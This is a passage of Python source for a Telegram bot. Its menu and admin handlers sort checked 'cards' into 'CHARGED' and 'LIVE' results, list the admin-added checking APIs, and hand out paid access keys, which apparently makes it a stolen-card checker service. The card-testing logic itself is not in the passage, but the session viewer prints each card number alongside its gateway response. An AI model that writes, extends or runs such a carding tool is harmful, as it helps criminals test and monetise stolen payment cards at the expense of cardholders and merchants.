        "━━━━━━━━━━━━━━━━━━━━━\n"
        "<i>Contact admin.</i>",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="🔙 Back", callback_data="menu_back")]
        ]),
    )
    await c.answer()

@router.callback_query(F.data == "menu_back")
async def cb_back(c: CallbackQuery):
    img = STATE.get("welcome_image")
    try:
        if img and c.message.photo:
            await c.message.edit_caption(caption=welcome_text(), reply_markup=welcome_kb())
        elif c.message.photo:
            await c.message.edit_caption(caption=welcome_text(), reply_markup=welcome_kb())
        else:
            await c.message.edit_text(welcome_text(), reply_markup=welcome_kb())
    except Exception:
        await c.message.answer(welcome_text(), reply_markup=welcome_kb())
    await c.answer()

@router.callback_query(F.data == "close")
async def cb_close(c: CallbackQuery):
    try:
        await c.message.delete()
    except Exception:
        pass
    await c.answer()

@router.callback_query(F.data == "sess_stop")
async def cb_sess_stop(c: CallbackQuery):
    sess = SESSIONS.get(c.from_user.id)
    if sess and sess.get("running"):
        sess["cancel"] = True
        await c.answer("🛑 Stopping...")
    else:
        await c.answer("Nothing running.")

@router.callback_query(F.data.startswith("sess_"))
async def cb_sess_view(c: CallbackQuery):
    uid = c.from_user.id
    sess = SESSIONS.get(uid)
    if not sess:
        await c.answer("No active session.")
        return
    data = c.data
    results = list(sess["results"].values())
    if data == "sess_all":
        group = results
        label = "All"
    elif data == "sess_charged":
        group = [r for r in results if r["category"] == "CHARGED"]
        label = "Charged"
    elif data == "sess_approved":
        group = [r for r in results if r["category"] in ("CHARGED", "LIVE")]
        label = "Approved"
    else:
        await c.answer()
        return
    if not group:
        await c.answer(f"No {label} cards yet.")
        return
    lines = [f"<b>{label} ({len(group)})</b>", ""]
    for r in group[:40]:
        lines.append(f"<code>{r['card']}</code> ➔ {r['response']}")
    text = "\n".join(lines)
    if len(text) > 3800:
        text = text[:3800] + "\n..."
    await c.message.answer(text)
    await c.answer()

@router.callback_query(F.data == "admin_panel")
async def cb_admin_panel(c: CallbackQuery):
    if not is_admin(c.from_user.id):
        await c.answer("Not available.", show_alert=False)
        return
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🔑 Gen Key", callback_data="admin_genkey"),
         InlineKeyboardButton(text="📋 List Keys", callback_data="admin_listkeys")],
        [InlineKeyboardButton(text="🌐 Add API", callback_data="admin_addapi"),
         InlineKeyboardButton(text="📋 List APIs", callback_data="admin_listapis")],
        [InlineKeyboardButton(text="🚀 Set Admin GC", callback_data="admin_setgc"),
         InlineKeyboardButton(text="🖼 Set Image", callback_data="admin_setimage")],
        [InlineKeyboardButton(text="👥 Users", callback_data="admin_users")],
        [InlineKeyboardButton(text="❌ Close", callback_data="close")],
    ])
    try:
        await c.message.edit_text("🛡️ <b>Admin Panel</b>", reply_markup=kb)
    except Exception:
        await c.message.answer("🛡️ <b>Admin Panel</b>", reply_markup=kb)
    await c.answer()

@router.callback_query(F.data == "admin_genkey")
async def cb_admin_genkey(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    k = gen_key()
    STATE["keys"][k] = {"used": False, "owner": None, "created": int(time.time())}
    save_state()
    await c.message.answer(f"🔑 <code>{k}</code>")
    await c.answer()

@router.callback_query(F.data == "admin_listkeys")
async def cb_admin_listkeys(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    keys = STATE.get("keys", {})
    if not keys:
        await c.answer("No keys yet.")
        return
    lines = []
    for k, v in list(keys.items())[-30:]:
        status = "✅" if v.get("used") else "🟢"
        lines.append(f"{status} <code>{k}</code>")
    await c.message.answer("🔑 <b>Keys</b>\n" + "\n".join(lines))
    await c.answer()

@router.callback_query(F.data == "admin_addapi")
async def cb_admin_addapi(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    await c.message.answer("Send <code>/addapi https://endpoint.url/</code>")
    await c.answer()

@router.callback_query(F.data == "admin_listapis")
async def cb_admin_listapis(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    if not STATE["apis"]:
        await c.answer("No APIs.")
        return
    lines = [f"{i+1}. <code>{u}</code>" for i, u in enumerate(STATE["apis"])]
    await c.message.answer("🌐 <b>APIs</b>\n" + "\n".join(lines))
    await c.answer()

@router.callback_query(F.data == "admin_setgc")
async def cb_admin_setgc(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    await c.message.answer("Send <code>/laudapromax -100xxxxxxxxxx</code>")
    await c.answer()

@router.callback_query(F.data == "admin_setimage")
async def cb_admin_setimage(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    await c.message.answer("Reply to a photo with <code>/setimage</code>")
    await c.answer()

@router.callback_query(F.data == "admin_users")
async def cb_admin_users(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    users = STATE.get("users", {})
    if not users:
        await c.answer("No users.")
        return
    lines = []
    for uid, info in list(users.items())[:50]:
        lines.append(f"<code>{uid}</code> — {'✅' if info.get('access') else '❌'} — @{info.get('username','')}")
    await c.message.answer("👥 <b>Users</b>\n" + "\n".join(lines))
    await c.answer()

# ═══════════════════════════════════════════════════════════════
# HEALTHCHECK & MAIN
# ═══════════════════════════════════════════════════════════════
async def health(request):
    return web.json_response({"status": "ok", "uptime": int(time.time())})

async def start_health_server():
    app = web.Application()
    app.router.add_get("/", health)
    app.router.add_get("/health", health)
    runner = web.AppRunner(app)
    await runner.setup()
    site = web.TCPSite(runner, "0.0.0.0", PORT)
    await site.start()
    log.info(f"Health server on :{PORT}")

async def main():
    if not BOT_TOKEN:
        raise SystemExit("BOT_TOKEN env required")
    await start_health_server()
    log.info("Starting bot polling...")
    await dp.start_polling(bot, allowed_updates=dp.resolve_used_update_types())

if __name__ == "__main__":
    asyncio.run(main())
